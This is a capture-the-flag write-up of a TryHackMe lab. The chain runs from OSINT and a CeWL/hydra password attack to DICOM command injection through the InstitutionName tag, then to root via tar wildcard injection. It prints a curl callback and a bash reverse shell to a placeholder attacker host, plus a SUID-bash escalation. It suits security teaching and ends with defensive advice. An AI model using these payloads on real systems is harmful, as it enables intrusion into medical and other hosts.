# SQ3: Doctor's Orders

> Part of the Advent of Cyber 2026 Sidequest writeup series by Spark.Cakes. Flags, credentials and instance identifiers are redacted.

**TryHackMe — Advent of Cyber 2026, Side Quest 3**

| | |
|---|---|
| **Difficulty** | Medium |
| **Theme** | OSINT → DICOM / PACS abuse → privilege escalation |
| **Flags** | User + root, both recovered (values redacted in this version) |
| **Target** | `<target>` |

> Instance addresses, credentials, AE titles and flag values are redacted in
> this version. Placeholders such as `<target>`, `<calling-ae>` and
> `<called-ae>` stand in for the values from the live instance.

## Contents

- [At a glance](#at-a-glance)
- [Prologue — trouble at the clinic](#prologue--trouble-at-the-clinic)
- [1. First contact — three doors, one of them medical](#1-first-contact--three-doors-one-of-them-medical)
- [2. A handle that walks at night](#2-a-handle-that-walks-at-night)
- [3. His own posts are the wordlist](#3-his-own-posts-are-the-wordlist)
- [4. Inside PeakBook — the extortion thread](#4-inside-peakbook--the-extortion-thread)
- [5. Talking to the PACS](#5-talking-to-the-pacs)
- [6. User flag — command injection through a DICOM tag](#6-user-flag--command-injection-through-a-dicom-tag)
- [7. Root — the backup script trusts filenames](#7-root--the-backup-script-trusts-filenames)
- [What did not work](#what-did-not-work)
- [Closing thoughts](#closing-thoughts)
- [Defensive takeaways](#defensive-takeaways)
- [Flag summary](#flag-summary)

## At a glance

| # | Flag | Where it lives | The step that got us there |
|---:|---|---|---|
| 1 | `THM{████████████████████████}` | User flag, readable by the `orthanc` service account | OSINT chain → stolen AE titles → DICOM `InstitutionName` command injection via C-STORE |
| 2 | `THM{████████████████████████}` | Root flag under `/root` | Root cron runs `tar czf ... *` in a directory writable by `orthanc` → tar wildcard injection |

The chain in one line:

> town portal OSINT → identify `RidgeRunner_84` → CeWL wordlist from his own
> posts, mangled with years → reused PeakBook login → private messages with
> the GP → photographed DICOM console with both AE titles → C-ECHO accepted
> → dcmtk `storescp` fingerprinted → C-STORE with a poisoned
> `InstitutionName` tag → shell as `orthanc` → tar checkpoint wildcard in a
> root backup cron → root flag.

## Prologue — trouble at the clinic

Cypher Creek's medical centre has a problem that does not show up on any
scan of the patients: somebody is leaning on the town GP, Dr Will Wellby,
and quietly siphoning imaging studies out of the clinic. Sheriff Hashley's
ask is simple to state and awkward to do — work out who is behind it,
retrace how they got into the imaging system, walk the same path in, and
then climb to root.

There is no starter credential and no briefing document. Everything needed
is lying around the town's retro web portal, the CypherCreek Cyberspace,
in plain sight of anyone patient enough to read a small town's gossip
properly. That is the shape of the whole room: the technical bugs at the
end are almost polite; the hard part is earning the right to reach them.

## 1. First contact — three doors, one of them medical

A port scan of `<target>` comes back short and honest:

| Port | Service | Notes |
|---:|---|---|
| 22 | SSH | Public-key only — password guessing is a dead end here |
| 8080 | HTTP | The CypherCreek Cyberspace portal, a bundle of fake social sites |
| 11112 | DICOM | Medical imaging protocol — the PACS the clinic sends studies to |

DICOM is the protocol scanners and X-ray machines use to hand studies to a
PACS (picture archiving and communication system). Finding one exposed on
the same host as a town gossip portal is the room in miniature: the social
layer and the clinical layer are wired together, and the join is where the
attacker lives.

Poking the DICOM port blind is pointless — it wants to be addressed by
name, and we do not know the name yet. So the portal comes first.

## 2. A handle that walks at night

The portal hosts several small social sites, and the trick is that no
single one of them tells the story. Each one only makes sense once the
previous one has pointed at it.

On the **Town Cryer** forum, most members talk about the weather, the
Yeti, and each other. One account does not fit the pattern:
`RidgeRunner_84`, a self-described independent contractor from the quiet
end of town, fond of long walks, local history, and other people's
business. His posts keep circling Clinic Road after dark — back paths,
lit windows, a man who knows exactly which blinds get left open. It reads
less like a hobby and more like a surveillance log with the serial numbers
filed off.

**Handle Hunter** exists to cross-reference exactly this kind of handle.
`RidgeRunner_84` shows up on Town Cryer and on **Trekkie**, where his
night-walk GPS tracks hug the clinic. He is also present on **PeakBook**,
the town's private, members-only social network — which cannot be
searched from outside. That last fact is the tell: whatever he actually
does, he does it where the town cannot watch.

So the target is a person, not a service. The next question is how to get
inside his private account.

## 3. His own posts are the wordlist

The forum, helpfully, documents its own attack. In a thread about
password managers, another member describes cracking somebody's login by
scraping their public posts into a wordlist: people choose a word they
love and stick a year on the end, and that is usually the whole password.
`RidgeRunner_84` replies, in public, that he has used the same login for
years, everywhere, and never written it down.

That is an invitation with the method attached:

1. **Harvest his vocabulary.** CeWL against his public posts pulls out the
   words he actually uses — including, buried in a hashtag, his favourite
   dessert, which he also named his old cabin dog after. A word he loves,
   in his own writing.
2. **Mangle like a human.** Capitalise each candidate and append years —
   his posts suggest a sensible range — plus the usual trailing `!`, `1`
   and `123` variants.
3. **Try the result against PeakBook.** The reused-everywhere login is the
   one guarding the private network.

```bash
# collect the words he uses in public
cewl -d 2 -m 3 --lowercase -w words.txt http://<target>:8080/towncryer/

# capitalise + append years / common suffixes with a small script
# (or hashcat rules) -> mangled.txt

# the reused login, tried where it matters
hydra -L users.txt -P mangled.txt <target> -s 8080 -f \
  http-post-form "/peakbook/:login=^USER^&password=^PASS^:F=Invalid"
```

The password that falls out is exactly the pattern the forum warned
about: a capitalised favourite word with a meaningful year behind it. The
value itself stays out of this writeup; the shape of it is the lesson.

## 4. Inside PeakBook — the extortion thread

Logging in as `RidgeRunner_84` puts a name to the handle: **Ben Dit** —
say it quickly and the room's sense of humour lands. His bio promises
discretion and no questions. More importantly, he is connected to Dr Will
Wellby, and the private message thread between them is the entire crime,
written down by the criminal:

- Ben pressures the doctor: keep the imaging system talking to him, and
  the patients' blood work stays off the town forum.
- He sends the doctor to the X-ray console, into the DICOM destinations
  configuration, and tells him to photograph the whole screen — uncropped,
  that night.
- The doctor complies, and the photo is attached to the thread.

The attachment is a picture of the **RadiantView** modality console, and
it contains the one thing the DICOM port has been waiting for. The County
PACS entry — an Orthanc server — is listed with its **Called AE title**,
the name the destination expects to be addressed by, alongside the X-ray
machine's own **Calling AE title**, the name the sender presents. A note
on the screen makes the rule explicit: associations that do not use that
exact Called AE title are rejected.

In DICOM, an AE title (Application Entity title) is how devices name each
other. It is an identifier, not a credential — but here it is being used
as the only gate, and a photographed console screen has just handed over
both halves of it. The Called AE title is also the room's first answer,
which tells you how central that one string is.

## 5. Talking to the PACS

With the stolen pair of names, the DICOM service stops being a locked
door and becomes a conversation:

```bash
echoscu <target> 11112 -aet <calling-ae> -aec <called-ae>
# Association Accepted
# Echo Response (Status: 0x0000 - Success)
```

A wrong Called AE title gets the association refused outright; the right
one is accepted immediately. From there, fingerprinting is a matter of
asking the server what it can do:

- It advertises an `OFFIS_DCMTK` implementation.
- **C-ECHO** works — the DICOM ping.
- **C-STORE** works — pushing an image *to* the server.
- **C-FIND**, **C-GET** and **C-MOVE** abort as soon as they are actually
  used, even though their presentation contexts are accepted during
  association setup.

That combination is the signature of a dcmtk `storescp` storage receiver:
a service whose whole job is to accept incoming studies and file them.
There is no query path to abuse. The only verb that matters is *push* —
which means the attack surface is whatever the receiver does with a study
once it lands.

## 6. User flag — RCE via DICOM metadata injection

The PACS server (or an associated report-processing job) passes the DICOM
`InstitutionName` tag — (0008,0080), VR `LO`, 64-character limit — into a
shell command unsanitised. Shell metacharacters in that field achieve
command injection on C-STORE.

Confirmation was out-of-band. Build a test object with `pydicom`, put a
callback in the tag, and watch a listener:

```python
import pydicom
from pydicom.data import get_testdata_file
from pydicom.uid import generate_uid

ATTACKER_IP = "<attacker>"

ds = pydicom.dcmread(get_testdata_file('CT_small.dcm'))
ds.file_meta.MediaStorageSOPInstanceUID = generate_uid()
ds.SOPInstanceUID = ds.file_meta.MediaStorageSOPInstanceUID
ds.StudyInstanceUID = generate_uid()
ds.SeriesInstanceUID = generate_uid()

ds.InstitutionName = f"x;curl -s http://{ATTACKER_IP}:8000/HIT_InstitutionName;"
ds.save_as("inj.dcm", write_like_original=False)
```

```bash
python3 -m http.server 8000        # listener
storescu -aec <called-ae> -aet <calling-ae> <target> 11112 inj.dcm
```

The listener received the callback hit — unsanitised shell execution of the
field value, confirmed.

> **Note:** each push needs fresh `SOPInstanceUID` / `StudyInstanceUID` /
> `SeriesInstanceUID` values (`generate_uid()`), or the PACS silently
> rejects or ignores the duplicate.

Exploitation is the same field with the payload swapped, still well under
the 64-character VR limit:

```python
ds.InstitutionName = f"x;bash -c 'bash -i >& /dev/tcp/{ATTACKER_IP}/4444 0>&1';"
```

```bash
nc -lvnp 4444
storescu -aec <called-ae> -aet <calling-ae> <target> 11112 inj2.dcm
```

The shell landed on the `nc` listener as `orthanc`, the service account
running the receiver — initial foothold obtained, and the user flag is
readable from that context:

```text
THM{████████████████████████}
```

Worth pausing on how ordinary this bug is. Nothing about DICOM is exotic
here — a string field from an untrusted network peer reached a shell
unescaped. The medical protocol is just the delivery van; the vulnerability
is the same one that has lived in upload handlers for thirty years.

## 7. Root — the backup script trusts filenames

Enumeration as `orthanc` turns up the clinic's housekeeping: a root-owned
cron job archiving a world-writable directory.

```bash
cat /etc/cron.d/orthanc-backup
# */5 * * * * root /opt/cypher-imaging/bin/backup-archive.sh >/dev/null 2>&1

cat /opt/cypher-imaging/bin/backup-archive.sh
# cd /var/lib/orthanc/archive && tar czf /var/backups/orthanc-archive.tgz *
```

`tar` is invoked with an unglobbed `*` over a directory the `orthanc` user
can write to — classic GTFOBins wildcard/checkpoint injection, running as
root every five minutes. Filenames are therefore options:

```bash
cd /var/lib/orthanc/archive

cat > shell.sh <<'SH'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash
SH
chmod +x shell.sh

touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh shell.sh"
```

Wait for the cron job to fire (up to five minutes). Tar's glob expansion
picks up the two dash-prefixed filenames as flags, runs `shell.sh` as root,
and drops a SUID copy of bash:

```bash
/tmp/rootbash -p
```

Root shell obtained, and with it the root flag:

```text
THM{████████████████████████}
```

No memory corruption, no kernel bug — a glob, a writable directory, and a
cron job with more privilege than the data it touches. The clinic's own
backup routine finishes the job the extortionist started.

## What did not work

- **SSH** — public-key only. There is no password surface to guess
  against, and no key is handed out anywhere in the chain.
- **DICOM queries** — C-FIND, C-GET and C-MOVE look available during
  association negotiation because their presentation contexts are
  accepted, then abort the moment a real query is sent. Accepted context
  does not mean supported operation; the fingerprint says receiver, and a
  receiver only takes pushes.
- **Guessing the AE title** — the Called AE title is checked exactly and
  rejected otherwise. It has to be earned from the OSINT chain; there is
  no shortcut around the social layer.
- **Searching PeakBook from outside** — the private network is not
  indexed. The reused password is the only way in, which is precisely why
  the room teaches the CeWL pattern before asking for it.

## Closing thoughts

Doctor's Orders is two rooms stitched together, and the stitch is the
point. The first half is pure people-work: a handle, a hashtag, a reused
password, a frightened doctor with a phone camera. The second half is
pure machine-work: an AE title used as a lock, a metadata field reaching
a shell, a backup glob running as root. Neither half is reachable without
the other — the DICOM bugs are unreachable until the OSINT produces the
names, and the OSINT is trivia until it is spent on the protocol.

That is also the story the room is telling about the clinic itself. The
imaging system was never breached through the imaging system. It was
breached through a man's posting habits, a doctor's fear, and a
photograph of a configuration screen. The technology only failed after
the people already had.

## Defensive takeaways

- **Public posts are a wordlist.** Anything a person writes about
  themselves — favourites, pets, places, years that matter — is candidate
  password material. Unique passwords per site, ideally from a manager,
  break this chain at step one.
- **Reuse turns one leak into every leak.** A password pattern that works
  on a forum worked on the private network too. One account's compromise
  should never be a skeleton key.
- **Identifiers are not secrets.** AE titles name devices; they were
  never designed to authenticate them. A service that treats a name as a
  credential is one screenshot away from open.
- **Treat metadata as hostile input.** InstitutionName arrived from the
  network and reached a shell unquoted. Every field from an untrusted
  peer needs validation or, better, never to touch a shell at all — use
  argument arrays, not command strings.
- **Never archive a writable directory with a bare glob.** `tar czf
  out.tgz *` lets filenames become flags. Use `--` before the file list,
  an explicit list, or archive from a directory the service account
  cannot write to.
- **Privilege should match the data.** A root cron job archiving files a
  service account can create is a privilege-escalation bridge by design.
  Run backups as the least-privileged user that can read the data.

## Flag summary

| # | Where | Flag |
|---:|---|---|
| 1 | User flag, readable as `orthanc` | `THM{████████████████████████}` |
| 2 | Root flag, via SUID bash from the backup cron | `THM{████████████████████████}` |

Flag values omitted to keep this write-up spoiler-light.

---

## Series navigation

[← SQ2](https://github.com/its-sparky/SQ2-AoC-2026-Box-Office_writeup) · [SQ4 →](https://github.com/its-sparky/SQ4-AoC-2026-Hand-Me-Down_writeup)
